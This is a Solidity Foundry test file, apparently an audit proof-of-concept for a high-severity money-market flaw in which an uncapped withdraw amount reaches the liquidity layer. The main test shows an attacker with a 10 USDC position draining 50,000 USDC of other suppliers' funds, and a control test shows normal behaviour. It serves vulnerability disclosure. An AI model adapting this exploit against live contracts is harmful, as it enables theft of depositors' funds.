// SPDX-License-Identifier: BUSL-1.1
pragma solidity ^0.8.21;

import { MoneyMarketTest } from "../foundry/moneyMarket/main.sol";

/// MTH-H1: Money Market normal withdraw (operateModule/helpers.sol:446-481) clamps the raw amount debited from
/// the position at the position's balance (:461) but passes the user's uncapped supplyAmount_ to
/// LIQUIDITY.operate (:480). A supplier with a tiny position and no debt withdraws other suppliers' funds.
contract MTH_H1 is MoneyMarketTest {
    address victim = makeAddr("mthVictim");
    address attacker = makeAddr("mthAttacker");
    address honest = makeAddr("mthHonest");

    uint256 constant USDC_INDEX = 2; // ETH = 1, USDC = 2 (listed by _listUSDC)
    uint256 constant VICTIM_SUPPLY = 100_000e6;
    uint256 constant ATTACKER_SUPPLY = 10e6;
    uint256 constant ATTACK_WITHDRAW = 50_000e6;

    function _supplyNew(address who, uint256 amount) internal returns (uint256 nftId, uint256 posIdx) {
        deal(address(USDC), who, amount);
        vm.startPrank(who);
        USDC.approve(address(moneyMarket), type(uint256).max);
        (nftId, posIdx) = moneyMarket.operate(0, 0, abi.encode(1, USDC_INDEX, amount));
        vm.stopPrank();
    }

    function test_MTH_H1_tinyPositionWithdrawsOthersFunds() public {
        _listUSDC(); // also creates the USDC buffer position (10k supply / 5k borrow)

        // Victim: large normal supply position (type 1)
        (uint256 victimNft, uint256 victimPos) = _supplyNew(victim, VICTIM_SUPPLY);
        assertEq(USDC.balanceOf(victim), 0);

        // Attacker: mints an NFT with a tiny supply
        (uint256 attNft, uint256 attPos) = _supplyNew(attacker, ATTACKER_SUPPLY);
        assertEq(USDC.balanceOf(attacker), 0);

        // Attacker withdraws 5,000x what they supplied via a normal withdraw on their own position
        vm.prank(attacker);
        moneyMarket.operate(attNft, attPos, abi.encode(-int256(ATTACK_WITHDRAW), attacker));

        uint256 received = USDC.balanceOf(attacker);
        emit log_named_uint("attacker supplied (USDC 6dp)", ATTACKER_SUPPLY);
        emit log_named_uint("attacker received (USDC 6dp)", received);
        emit log_named_uint("attacker net gain (USDC 6dp)", received - ATTACKER_SUPPLY);

        // IMPACT 1: attacker gained far more than they supplied
        assertEq(received, ATTACK_WITHDRAW, "attacker received the full uncapped amount");
        assertGt(received, ATTACKER_SUPPLY * 100, "attacker gain > 100x supplied");

        // Attacker's position was only debited its own (tiny) balance: a further withdraw-all gets nothing
        // (position deleted / zero), confirming the bookkeeping cap at :461.
        vm.prank(attacker);
        (bool ok,) = address(moneyMarket).call(
            abi.encodeWithSelector(moneyMarket.operate.selector, attNft, attPos, abi.encode(type(int256).min, attacker))
        );
        emit log_named_uint("attacker 2nd withdraw-all succeeded (1=yes)", ok ? 1 : 0);
        assertEq(USDC.balanceOf(attacker), received, "no further funds for attacker");

        // IMPACT 2: victim can no longer withdraw their full position
        // MM supply at Liquidity ~= 10,000 (buffer) + 100,000 (victim) + 10 (attacker) - 50,000 = 60,010 USDC
        // while positions still claim 10,000 + 100,000 = 110,000 USDC.
        vm.prank(victim);
        vm.expectRevert();
        moneyMarket.operate(victimNft, victimPos, abi.encode(type(int256).min, victim));

        // Victim can at most withdraw what's left of the Money Market's supply at Liquidity
        vm.prank(victim);
        moneyMarket.operate(victimNft, victimPos, abi.encode(-int256(60_000e6), victim));
        emit log_named_uint("victim recovered (USDC 6dp)", USDC.balanceOf(victim));
        vm.prank(victim);
        vm.expectRevert();
        moneyMarket.operate(victimNft, victimPos, abi.encode(type(int256).min, victim));
        assertLt(USDC.balanceOf(victim), VICTIM_SUPPLY, "victim lost funds");
    }

    /// Control: a withdraw within the user's own position behaves normally.
    function test_MTH_H1_control_withdrawWithinPosition() public {
        _listUSDC();
        _supplyNew(victim, VICTIM_SUPPLY);
        (uint256 nft, uint256 pos) = _supplyNew(honest, 1_000e6);

        vm.prank(honest);
        moneyMarket.operate(nft, pos, abi.encode(-int256(400e6), honest));
        assertEq(USDC.balanceOf(honest), 400e6, "partial withdraw pays exactly the requested amount");

        // remaining ~600 still in the position and withdrawable
        vm.prank(honest);
        moneyMarket.operate(nft, pos, abi.encode(type(int256).min, honest));
        uint256 total = USDC.balanceOf(honest);
        emit log_named_uint("honest total withdrawn (USDC 6dp)", total);
        assertApproxEqAbs(total, 1_000e6, 1e6, "user gets back ~what they supplied");
        assertLe(total, 1_000e6, "never more than supplied");
    }
}
